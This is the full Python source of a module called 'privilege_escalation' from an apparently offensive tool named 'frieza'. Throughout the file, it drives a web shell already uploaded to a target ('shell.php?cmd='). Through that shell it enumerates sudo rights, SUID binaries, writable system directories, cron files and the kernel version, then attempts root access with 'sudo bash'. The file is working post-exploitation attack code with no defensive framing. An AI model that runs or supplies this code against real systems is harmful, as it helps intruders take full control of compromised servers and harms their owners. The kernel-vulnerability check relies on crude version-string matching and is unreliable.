# ============================================================================
# FILE: frieza/modules/privilege_escalation.py - COMPLETE VERSION
# ============================================================================
import requests
import urllib3
import re
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class PrivilegeEscalation:
    """Advanced privilege escalation testing module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"  # Assumes shell is uploaded
    
    def check_sudo(self):
        """Check if sudo privileges are available."""
        try:
            command = "sudo -l"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            if "ALL" in response.text or "NOPASSWD" in response.text:
                return True
        except Exception:
            pass
        
        return False
    
    def check_suid_binaries(self):
        """
        Find SUID binaries that can be exploited.
        
        Returns:
            list: List of SUID binaries
        """
        try:
            command = "find / -perm -4000 -type f 2>/dev/null"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=30, verify=False)
            
            if response.text:
                # Parse output
                binaries = [line.strip() for line in response.text.split('\n') if line.strip()]
                return binaries
        except:
            pass
        
        return []
    
    def check_writable_paths(self):
        """Find writable system paths."""
        try:
            command = "find / -writable -type d 2>/dev/null | grep -E '(bin|sbin|etc)'"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=30, verify=False)
            
            if response.text:
                paths = [line.strip() for line in response.text.split('\n') if line.strip()]
                return paths
        except:
            pass
        
        return []
    
    def check_cron_jobs(self):
        """Check for exploitable cron jobs."""
        try:
            commands = [
                "cat /etc/crontab",
                "crontab -l",
                "ls -la /etc/cron.d/",
                "cat /var/spool/cron/crontabs/*"
            ]
            
            results = {}
            for cmd in commands:
                response = self.session.get(f"{self.shell_url}?cmd={quote(cmd)}", timeout=10, verify=False)
                if response.text and len(response.text) > 10:
                    results[cmd] = response.text
            
            return results
        except:
            pass
        
        return {}
    
    def check_kernel_exploits(self):
        """Check for known kernel exploits."""
        try:
            # Get kernel version
            command = "uname -a"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            if response.text:
                # Parse kernel version
                kernel_version = response.text.strip()
                
                # Known vulnerable kernel versions (simplified)
                vulnerable_keywords = ['2.6.', '3.', '4.4.', '4.8.']
                
                for keyword in vulnerable_keywords:
                    if keyword in kernel_version:
                        return {
                            'kernel': kernel_version,
                            'potentially_vulnerable': True,
                            'suggestion': 'Check for kernel exploits (DirtyCOW, etc.)'
                        }
                
                return {
                    'kernel': kernel_version,
                    'potentially_vulnerable': False
                }
        except:
            pass
        
        return {}
    
    def exploit(self):
        """
        Attempt privilege escalation using discovered vectors.
        
        Returns:
            str: Result of exploitation
        """
        if self.print_func:
            self.print_func("  🔓 Attempting privilege escalation...", 'yellow')
        
        # Check sudo first
        if self.check_sudo():
            if self.print_func:
                self.print_func("    ✓ Sudo access available!", 'green')
            
            try:
                command = "sudo bash -c 'whoami'"
                response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
                
                if 'root' in response.text.lower():
                    return f"✓ Privilege escalation successful - Now running as: {response.text.strip()}"
                else:
                    return f"Sudo available but escalation failed: {response.text}"
            except Exception as e:
                return f"Error during sudo exploitation: {str(e)}"
        
        # Check SUID binaries
        suid_bins = self.check_suid_binaries()
        if suid_bins:
            if self.print_func:
                self.print_func(f"    ⚠ Found {len(suid_bins)} SUID binaries", 'yellow')
            
            # Check for exploitable ones
            exploitable = [b for b in suid_bins if any(x in b for x in ['nmap', 'vim', 'find', 'bash', 'less', 'more'])]
            
            if exploitable:
                return f"⚠ Found potentially exploitable SUID binaries: {', '.join(exploitable[:3])}"
            else:
                return f"Found {len(suid_bins)} SUID binaries (none obviously exploitable)"
        
        # Check writable paths
        writable = self.check_writable_paths()
        if writable:
            if self.print_func:
                self.print_func(f"    ⚠ Found {len(writable)} writable system paths", 'yellow')
            return f"⚠ Found writable system paths: {', '.join(writable[:3])}"
        
        # Check cron jobs
        cron_jobs = self.check_cron_jobs()
        if cron_jobs:
            if self.print_func:
                self.print_func(f"    ⚠ Found cron jobs", 'yellow')
            return f"⚠ Found {len(cron_jobs)} cron job files - Review manually for exploitation"
        
        # Check kernel
        kernel_info = self.check_kernel_exploits()
        if kernel_info.get('potentially_vulnerable'):
            return f"⚠ {kernel_info.get('suggestion')} - Kernel: {kernel_info.get('kernel')}"
        
        return "✗ No obvious privilege escalation vector found"